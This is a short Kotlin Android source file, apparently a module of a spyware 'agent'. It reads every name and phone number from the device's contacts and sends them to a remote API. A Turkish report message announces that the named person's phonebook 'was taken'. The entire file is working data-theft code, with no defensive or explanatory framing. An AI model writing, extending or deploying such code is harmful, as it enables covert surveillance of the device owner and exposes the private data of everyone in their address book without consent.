package com.swexy.agent

import android.content.Context
import android.provider.ContactsContract
import org.json.JSONArray
import org.json.JSONObject

object ContactsCollector {
    fun collect(ctx: Context) {
        val arr = JSONArray()
        val cursor = ctx.contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER
            ),
            null, null, null
        )
        cursor?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("name", c.getString(0) ?: "")
                    put("number", c.getString(1) ?: "")
                })
            }
        }
        ApiClient.send(ctx, JSONObject().apply {
            put("event", "rehber")
            put("contacts", arr)
            put("report", "📇 <b>{name}</b> adlı kişinin rehberi alındı (${arr.length()} kişi).")
        })
    }
}